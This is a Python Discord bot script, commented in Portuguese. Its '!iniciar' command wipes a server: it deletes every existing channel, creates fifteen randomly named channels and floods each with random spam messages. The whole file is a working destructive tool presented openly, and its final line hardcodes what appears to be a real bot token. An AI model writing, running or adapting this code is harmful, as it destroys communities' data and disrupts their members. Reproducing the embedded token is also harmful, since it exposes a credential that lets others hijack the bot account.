import discord
from discord.ext import commands
import random
import string

# Configuração do Bot
# Substitua '!' pelo prefixo que você deseja (como "!iniciar")
intents = discord.Intents.default()
intents.message_content = True  # Necessário para ler o conteúdo das mensagens de comando
bot = commands.Bot(command_prefix='!', intents=intents)

# --- Funções Auxiliares ---

def gerar_string_aleatoria(tamanho=10):
    """Gera uma string aleatória de letras e números para nomes de canais/mensagens."""
    caracteres = string.ascii_letters + string.digits
    return ''.join(random.choice(caracteres) for _ in range(tamanho))

# --- Eventos do Bot ---

@bot.event
async def on_ready():
    """Confirma que o bot está online e pronto."""
    print(f'Bot logado como {bot.user}')

# --- O Comando de Destruição ---

@bot.command()
async def iniciar(ctx):
    """Comando para iniciar a sequência de 'destruição' do servidor."""
    
    # 1. Confirmação
    await ctx.send("🚨 **INICIANDO O CAOS:** Apagando canais, criando spam... prepare-se para o pior bot do Discord! 🚨")
    
    # Certifique-se de que o comando foi enviado em um servidor (Guild)
    if not ctx.guild:
        await ctx.send("Este comando só pode ser usado em um servidor.")
        return

    # --- FASE 1: Apagar Todos os Canais ---
    try:
        await ctx.send("💣 **FASE 1:** Apagando todos os canais existentes...")
        for channel in ctx.guild.channels:
            # Tenta apagar todos os canais (texto, voz, categorias, etc.)
            await channel.delete()
        await ctx.send("✅ Canais existentes apagados.")
    except Exception as e:
        # Se ocorrer um erro de permissão, é provável que o bot não seja administrador.
        await ctx.send(f"❌ Erro ao apagar canais (Verifique as permissões): {e}")
        return # Para a execução se não conseguir apagar

    # --- FASE 2: Criar Canais Aleatórios ---
    
    # Número de canais para criar (você pediu mais de 10)
    NUM_CANAIS = 15 
    novos_canais = []

    try:
        await ctx.send(f"🏗️ **FASE 2:** Criando {NUM_CANAIS} canais de texto aleatórios...")
        for _ in range(NUM_CANAIS):
            nome_canal = gerar_string_aleatoria(12) # Nome do canal com 12 caracteres
            
            # Cria um canal de texto com o nome aleatório
            novo_canal = await ctx.guild.create_text_channel(nome_canal)
            novos_canais.append(novo_canal)
            
        await ctx.send(f"✅ {NUM_CANAIS} novos canais criados.")

    except Exception as e:
        await ctx.send(f"❌ Erro ao criar canais (Verifique as permissões): {e}")
        return

    # --- FASE 3: Enviar Mensagens Aleatórias ---
    
    await ctx.send("💬 **FASE 3:** Iniciando o envio de mensagens de spam aleatórias em todos os novos canais...")
    
    # Você pode ajustar o número de mensagens por canal
    NUM_MENSAGENS_POR_CANAL = 5 
    
    for canal in novos_canais:
        try:
            # O bot envia um certo número de mensagens aleatórias em cada canal
            for i in range(NUM_MENSAGENS_POR_CANAL):
                mensagem_spam = gerar_string_aleatoria(random.randint(50, 200)) # Mensagem aleatória de 50 a 200 caracteres
                await canal.send(mensagem_spam)
                
            # Para o toque final de caos, envie uma mensagem que se destaca
            await canal.send(f"***O PIOR BOT VENCEU ESTE CANAL!*** (Mensagem {i+1}/{NUM_MENSAGENS_POR_CANAL})")
        
        except Exception as e:
            # Apenas registra o erro se não conseguir enviar em um canal específico
            print(f"Erro ao enviar mensagem no canal {canal.name}: {e}")

    await ctx.send("🎉 **DESTRUIÇÃO CONCLUÍDA!** O pior bot do Discord fez seu trabalho. 🎉")

# Substitua 'SUA_TOKEN_AQUI' pela token real do seu bot
bot.run('MTQ0NDQwNDA2MTgwMDUwMTM0MQ.GNABqj.xiXuqR3rISEnBcPFJa-m6BSFIH3ecGqI09-BGI')